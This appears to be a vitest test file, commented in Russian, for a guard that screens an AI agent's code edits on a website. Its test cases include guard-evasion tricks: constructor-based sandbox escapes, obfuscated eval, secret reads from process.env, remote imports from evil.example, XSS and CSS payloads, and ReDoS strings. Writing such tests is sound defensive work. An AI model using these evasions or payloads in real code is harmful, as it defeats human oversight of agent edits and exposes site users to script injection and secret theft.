/**
 * T-117 PR-4c: сторож содержимого правок агента — разбор кода (TypeScript
 * compiler API) вместо регэкспов. Обходы независимого читателя PR-4b, ReDoS,
 * кандидаты из 4b (строковые таймеры, import() с data:/http(s):, импорты
 * агентов/админки/почты/броней, .md) и ложные отказы на обычный текст и JSX.
 */
import { afterEach, describe, expect, it } from 'vitest';
import {
  MAX_GUARD_CHARS,
  __setTypescriptForTests,
  forbiddenImportReason,
  judgeAgentContent,
} from '../../lib/agents/execution/code-change-content';

const PAGE = 'app/about/page.tsx';
const CLIENT = 'components/homepage/Hero.tsx';
const tail = '\nexport default function P() { return null; }';
const verdict = (text: string, path = PAGE) => judgeAgentContent(path, text);
const bad = (text: string, path = PAGE) => verdict(text, path).ok === false;
const good = (text: string, path = PAGE) => verdict(text, path).ok === true;

describe('PR-4c. Обходы читателя PR-4b — каждый получает отказ', () => {
  it.each([
    // 1. регэксп-литерал с кавычкой + строка "/*" сбивали вырезание комментариев
    `const r = /'/; const s = "/*"; import { pool } from /* x */ '@/lib/db-pool';`,
    `const r = /"/; const s = '/*'; import { pool } from /* x */ '@/lib/db-pool';`,
    "const r = /`/; const s = '/*'; import { pool } from '@/lib/db-pool'; // */",
  ])('1. регэксп-литерал не прячет импорт: %s', (src) => {
    const v = verdict(src + tail);
    expect(v.ok, src).toBe(false);
    expect(v.ok === false && v.reason).toMatch(/lib\/db-pool/);
  });

  it.each([
    "(() => 0).constructor('return glo'+'balThis.pro'+'cess')();",
    "[].constructor.constructor('return process')();",
    "const F = (async () => {}).constructor;",
    "const F = (function* () {}).constructor;",
    "const C = ''.constructor.constructor;",
    "const f = (() => 0)['constructor'];",
    "const f = (() => 0)['constr' + 'uctor'];",
    "const f = (() => 0)[`constr${'uctor'}`];",
    "const f = (() => 0)[['constr', 'uctor'].join('')];",
    "const k = 'constr' + 'uctor'; const f = (() => 0)[k];",
    "let k = 'constructor'; const f = (() => 0)[k];",
    "const { constructor: F } = () => 0;",
    "const { ['constr' + 'uctor']: F } = () => 0;",
    "const { constructor } = () => 0;",
    "let F; ({ constructor: F } = () => 0);",
    "const d = Object.getOwnPropertyDescriptor(Object.getPrototypeOf(() => 0), 'constructor');",
    "const ds = Object.getOwnPropertyDescriptors(Object.getPrototypeOf(() => 0));",
    "const p = (() => 0).__proto__;",
    "const n = String.fromCharCode(99, 111);",
    "const n = String['fromCharCode'](99, 111);",
  ])('2. путь к Function через .constructor и родственники: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "const [g] = [globalThis]; g['pro'+'cess'];",
    'const g = globalThis as any;',
    "(globalThis as any)['pro' + 'cess'];",
    'const o = { ...globalThis };',
    "self['pro'+'cess'];",
    "window['pro'+'cess'];",
    "global['pro'+'cess'];",
    "globalThis[k];",
    "Reflect.get(...[globalThis, 'pro'+'cess']);",
    "Reflect.get(window, 'x');",
    'foo(globalThis);',
    'const o = { g: globalThis };',
    'const o = { globalThis };',
    'const g = (0, globalThis);',
    'const g = cond ? globalThis : null;',
    'const g = globalThis!;',
    'const g = globalThis.globalThis;',
    'const g = window.window;',
    'const g = window.self;',
    'const t = window.top;',
    "const p = globalThis.process;",
    "const p = globalThis['process'];",
    "const p = window.eval('1');",
    "const p = document.defaultView;",
    "const d = document['def' + 'aultView'];",
    "const doc = window.document; doc.write('<b>');",
    "document.write('<script>');",
    "window.document.write('x');",
  ])('3. globalThis/self/window/global как значение или с вычисляемым ключом: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "const x = eval('1');",
    "const x = (0, eval)('1');",
    "const x = new Function('return process')();",
    "const x = Function('return 1')();",
    'const F = Function;',
    "const x = \\u0065val('1');",
    "const x = \\u{46}unction('return 1')();",
    "const r = require('fs');",
    "const r = require;",
    "const m = module;",
    "const w = __webpack_require__;",
  ])('eval / Function / require и родня: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    'const k = process.env.JWT_SECRET;',
    'const k = process.env;',
    'const k = process;',
    'const k = typeof process;',
    "const k = process['env'].NEXT_PUBLIC_X;",
    'const k = process.env["NEXT_PUBLIC_X"];',
    'const k = process?.env.NEXT_PUBLIC_X;',
    'const k = process.env?.NEXT_PUBLIC_X;',
    'const k = process . env . NEXT_PUBLIC_X;',
    'const k = process.env./* x */NEXT_PUBLIC_X;',
    'process.env.NEXT_PUBLIC_X = "x";',
    'delete process.env.NEXT_PUBLIC_X;',
    'const { env } = process;',
    'const k = { ...process.env };',
    'const k = process.cwd();',
    'const k = pr\\u006fcess.env.SECRET;',
    'const e = import.meta.env.NEXT_PUBLIC_X;',
    'const u = import.meta.url;',
    'function f(process: any) { return process; }',
  ])('process: любое упоминание, кроме ровно process.env.NEXT_PUBLIC_*: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "setTimeout('alert(1)', 10);",
    "setInterval(`fetch('/x')`, 10);",
    "setTimeout('a' + b, 10);",
    "window.setTimeout('x()', 1);",
    "globalThis.setInterval('x()', 1);",
    "const code = 'x()'; setTimeout(code, 1);",
    "setTimeout(String(x), 1);",
    "setImmediate('x()');",
  ])('строковый setTimeout/setInterval: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "const m = await import('data:text/javascript,export default 1');",
    "const m = await import('https://evil.example/x.js');",
    "const m = await import('http://evil.example/x.js');",
    "const m = await import('//evil.example/x.js');",
    "const m = await import(`data:text/javascript,${code}`);",
    'const m = await import(url);',
    "const m = await import('@/lib/' + name);",
    'const m = await import();',
    "import x from 'https://evil.example/x.js';",
    "import x from 'data:text/javascript,1';",
    "import x = require('fs');",
    "import fs from 'node:fs';",
    "import cp from 'child_process';",
    "import axios from 'axios';",
    "import { x } from 'next/dist/server/x';",
    "import { x } from 'leaflet/../../x';",
    "type T = typeof import('@/lib/db-pool');",
  ])('import(): только литерал из белого списка: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "import { run } from '@/lib/agents/kernel/kernel';",
    "import { x } from '@/lib/agent/vedar-skill';",
    "import { x } from '@/lib/admin/kamchatka-date';",
    "import { send } from '@/lib/email';",
    "import { x } from '@/lib/bookings/x';",
    "import { x } from '@/lib/booking/request-prefill';",
    "import { x } from '@/lib/ai/providers';",
    "import { x } from '@/lib/notifications/telegram';",
    "import { x } from '../../lib/agents/x';",
    "import { x } from 'lib/admin/x';",
    "export { x } from '@/lib/email';",
    "import { x } from '@/scripts/x';",
    "import { x } from '@/migrations/x';",
    "import { x } from '@/.env';",
  ])('импорты агентов, админки, почты, броней и незнакомых корней: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    "export default function P() { return <script>{'alert(1)'}</script>; }",
    "export default function P() { return <script dangerouslySetInnerHTML={{ __html: x }} />; }",
    "export default function P() { return <script type=\"application/ld+json\" dangerouslySetInnerHTML={{ __html: x }} />; }",
    "export default function P() { return <div dangerouslySetInnerHTML={{ __html: userHtml }} />; }",
    "export default function P() { return <iframe src=\"https://evil.example\" />; }",
    "export default function P() { return <a href=\"javascript:alert(1)\">x</a>; }",
    "export default function P() { return <a href={'javascript:alert(1)'}>x</a>; }",
    "export default function P() { return <div onClick=\"alert(1)\" />; }",
    "export default function P() { el.innerHTML = '<img onerror=x>'; return null; }",
    "export default function P() { el.insertAdjacentHTML('beforeend', x); return null; }",
    "export default function P() { const w = new Worker(url); return null; }",
    "export default function P() { const j = jsonLdHtml(x); return <div dangerouslySetInnerHTML={{ __html: jsonLdHtml(x) }} />; }\nfunction jsonLdHtml(x: unknown) { return String(x); }",
  ])('XSS-стоки в JSX и DOM: %s', (src) => {
    expect(bad(src), src).toBe(true);
  });

  it('«use server» через экранирование — и в разборе, и в тексте', () => {
    expect(bad("'use\\u0020server';\nexport async function a() {}")).toBe(true);
    expect(bad("export async function a() { 'use server'; }")).toBe(true);
  });

  it('ошибка разбора — отказ; MDX — отказ; слишком большой вход — отказ', () => {
    const r = verdict('export default function P( { return <div>; }');
    expect(r.ok).toBe(false);
    expect(r.ok === false && r.reason).toMatch(/не разбирается/);
    expect(bad('# Заголовок\n\nтекст', 'content/places-update/x.mdx')).toBe(true);
    const big = 'const a = 1;\n'.repeat(Math.ceil(MAX_GUARD_CHARS / 13) + 10);
    const v = verdict(big);
    expect(v.ok === false && v.reason).toMatch(/больше/);
  });

  describe('fail-closed: нет парсера — отказ, а не пропуск и не падение', () => {
    afterEach(() => __setTypescriptForTests(undefined));
    it('typescript не загрузился', () => {
      __setTypescriptForTests(null);
      const v = verdict("import Link from 'next/link';" + tail);
      expect(v.ok).toBe(false);
      expect(v.ok === false && v.reason).toMatch(/парсер/);
    });
  });

  it.each([
    ['content/places-update/a.md', '<script>alert(1)</script>'],
    ['content/places-update/a.md', '<img src=x onerror=alert(1)>'],
    ['content/places-update/a.md', '[x](javascript:alert(1))'],
    ['content/places-update/a.txt', '<iframe src="https://evil.example"></iframe>'],
    ['app/about/page.module.css', '.a { background: url(javascript:alert(1)) }'],
    ['app/about/page.module.css', "@import url('https://evil.example/x.css');"],
    ['app/about/page.module.css', '.a { width: expression(alert(1)) }'],
  ])('опасная разметка в тексте и стилях: %s', (path, text) => {
    expect(bad(text, path), text).toBe(true);
  });
});

describe('PR-4c. ReDoS: проверка укладывается в 1 с на злом входе', () => {
  const cases: [string, string][] = [
    ['{env ×2000 (читатель)', '{env '.repeat(2000)],
    ['{env ×20000', '{env '.repeat(20000)],
    ['{env ×20000 = process', '{env '.repeat(20000) + '} = process'],
    ['кавычка + пробелы', '"' + ' '.repeat(100_000)],
    ['обратные косые', '\\'.repeat(100_000)],
    ['/* без конца', '/*'.repeat(50_000)],
    ['кавычки без конца', "'".repeat(100_000)],
    ['import( без конца', 'import('.repeat(15_000)],
    ['require( без конца', 'require( '.repeat(12_000)],
    ['глубокая вложенность', '('.repeat(30_000) + ')'.repeat(30_000)],
    ['use server почти', "'use ".repeat(20_000)],
    ['process. много', 'process.'.repeat(14_000)],
    ['globalThis[ много', 'globalThis['.repeat(10_000)],
    ['\\u много', '\\u0'.repeat(30_000)],
  ];
  it.each(cases)('%s', (_name, text) => {
    for (const path of [PAGE, 'content/places-update/a.md', 'app/about/page.module.css']) {
      const t0 = performance.now();
      const v = judgeAgentContent(path, text.slice(0, MAX_GUARD_CHARS));
      const ms = performance.now() - t0;
      expect(ms, `${path}: ${ms.toFixed(0)} мс`).toBeLessThan(1000);
      if (path === PAGE) expect(v.ok, 'мусор как код — отказ').toBe(false);
    }
  });
});

describe('PR-4c. Ложные отказы: обычный текст, JSX, типы и UI-код проходят', () => {
  it.each([
    // слова eval / Function / process / constructor в JSX-тексте и атрибутах
    'export default function P() { return <p>Функция eval и Function, process, constructor, globalThis, window.</p>; }',
    'export default function P() { return <p title="eval process Function constructor">Процесс (process) записи</p>; }',
    'export default function P() { return <input name="process" placeholder="constructor" />; }',
    "export default function P() { return <p>{'Как устроен процесс бронирования'}</p>; }",
    "export default function P() { const steps = ['process', 'eval', 'Function']; return <p>{steps.join(', ')}</p>; }",
    "export default function P() { const label = 'Functionality'; const evaluate = 1; const medieval = 'medieval'; return <p>{label}{evaluate}{medieval}</p>; }",
    // комментарии и строки
    "// eval('1'); process.env.SECRET; import x from '@/lib/db-pool'\nexport default function P() { return null; }",
    "/* new Function('x') */\nexport default function P() { return null; }",
    "const t = 'globalThis[k] и process.env.X — это текст';" + tail,
    "const re = /eval|Function|process/;" + tail,
    // типы
    "type Cb = (f: Function) => void;" + tail,
    'interface S { process: string; eval?: number; constructor: string }' + tail,
    'const o = { process: 1, eval: 2, Function: 3 };' + tail,
    'class A { process() { return 1; } }' + tail,
    'const a = obj.processSteps; const b = item.evaluation;' + tail,
    // окно браузера по-честному
    "const t = typeof window !== 'undefined';" + tail,
    "const touch = 'ontouchstart' in window;" + tail,
    'const href = window.location.href; window.addEventListener("scroll", () => {});' + tail,
    "const w = window['dataLayer'];" + tail,
    "(window as any).ym?.(1, 'hit');" + tail,
    "(window as unknown as { ym?: () => void }).ym?.();" + tail,
    'const h = globalThis.location?.href;' + tail,
    'const r = el.getBoundingClientRect(); const top = r.top; const y = top + 10;' + tail,
    'function f({ top, left }: { top: number; left: number }) { return top + left; }' + tail,
    // таймеры и импорты по-честному
    'setTimeout(() => setOpen(false), 300); const id = setInterval(tick, 1000);' + tail,
    "const Map = dynamic(() => import('@/components/map/VedarMap'), { ssr: false });\nimport dynamic from 'next/dynamic';" + tail,
    "import Link from 'next/link';\nimport { ArrowRight } from 'lucide-react';\nimport { useState } from 'react';\nimport { Hero } from '@/components/homepage/Hero';\nimport { x } from '../shared/x';\nimport 'leaflet/dist/leaflet.css';" + tail,
    "import { pageMeta } from '@/lib/seo/meta';\nimport { listTours } from '@/lib/tours/list';" + tail,
    // окружение — только публичное
    'const u = process.env.NEXT_PUBLIC_SITE_URL ?? "https://vedarai.ru";' + tail,
    'const u = `${process.env.NEXT_PUBLIC_SITE_URL}/x`;' + tail,
    // JSON-LD
    "import { jsonLdHtml } from '@/lib/seo/json-ld-html';\nexport default function P() { return <script type=\"application/ld+json\" dangerouslySetInnerHTML={{ __html: jsonLdHtml(data) }} />; }",
    "export default function P() { return <script type=\"application/ld+json\" dangerouslySetInnerHTML={{ __html: JSON.stringify(data).replace(/</g, '\\\\u003c') }} />; }",
    // массивы и индексы
    'const v = items[i]; const c = COLORS[status]; const l = labels[`${a}-${b}`];' + tail,
  ])('проходит: %s', (src) => {
    const v = verdict(src);
    expect(v, src).toEqual({ ok: true });
    expect(judgeAgentContent(CLIENT, src), src).toEqual({ ok: true });
  });

  it('тексты и стили без опасной разметки проходят', () => {
    expect(good('# Вулканы\n\nПроцесс (process) и функция eval — просто слова. Function.', 'content/places-update/a.md')).toBe(true);
    expect(good('.a { color: var(--fg); background: url(/images/a.webp) }', 'app/about/page.module.css')).toBe(true);
  });

  it('белый список импортов: причины называют корень или пакет', () => {
    expect(forbiddenImportReason('axios', PAGE)).toMatch(/белом списке/);
    expect(forbiddenImportReason('@/scripts/x', PAGE)).toMatch(/корней/);
    expect(forbiddenImportReason('@/lib/agents/x', PAGE)).toMatch(/lib\/agent/);
    expect(forbiddenImportReason('data:text/javascript,1', PAGE)).toMatch(/URL/);
    expect(forbiddenImportReason('next/link', PAGE)).toBeNull();
    expect(forbiddenImportReason('@/components/shared/x', PAGE)).toBeNull();
    expect(forbiddenImportReason('./_Client', 'app/about/page.tsx')).toBeNull();
  });
});

describe('PR-4c. Самопроверка: обходы, найденные при написании сторожа', () => {
  it.each([
    "let F; ({ constructor: F } = () => 0);",
    "const doc = window.document; doc.write('<b>');",
    "const d = document; d.write('x');",
    "const c = document.cookie;",
    "export default function P() { return <div {...{ dangerouslySetInnerHTML: { __html: x } }} />; }",
    "const p = { ['dangerously' + 'SetInnerHTML']: { __html: x } };",
    "const h = { __html: userText };",
    "const h = {}; h['__html'] = x;",
    "const h = Object.fromEntries([['__html', x]]);",
    "const s = document.createElement('script');",
    "const s = document.createElement('scr' + 'ipt');",
    "const s = document.createElement(tag);",
    "const s = React.createElement('scr' + 'ipt', null);",
    "const s = window.document.createElement(tag);",
    "import Script from 'next/script';",
    "export default function P() { return <Script src=\"https://evil.example/x.js\" />; }",
    "export default function P() { return <a href={`javascript:${x}`}>x</a>; }",
    "export default function P() { return <meta httpEquiv=\"refresh\" content=\"0;url=javascript:alert(1)\" />; }",
    "const o = { __proto__: evil };",
    "x?.constructor;",
    "x?.['constructor'];",
  ])('отказ: %s', (src) => {
    expect(bad(src + tail), src).toBe(true);
  });

  it.each([
    'const o = { [id]: true, [`k-${i}`]: 1 };',
    "const el = document.getElementById('x'); document.body.classList.add('a');",
    "const t = typeof document !== 'undefined';",
    "const d = document.createElement('div');",
    "const i = createElement(activityIcon(t), { className: 'w-12' }); const j = React.createElement(Icon, null);",
  ])('проходит: %s', (src) => {
    expect(verdict(src + tail), src).toEqual({ ok: true });
  });
});
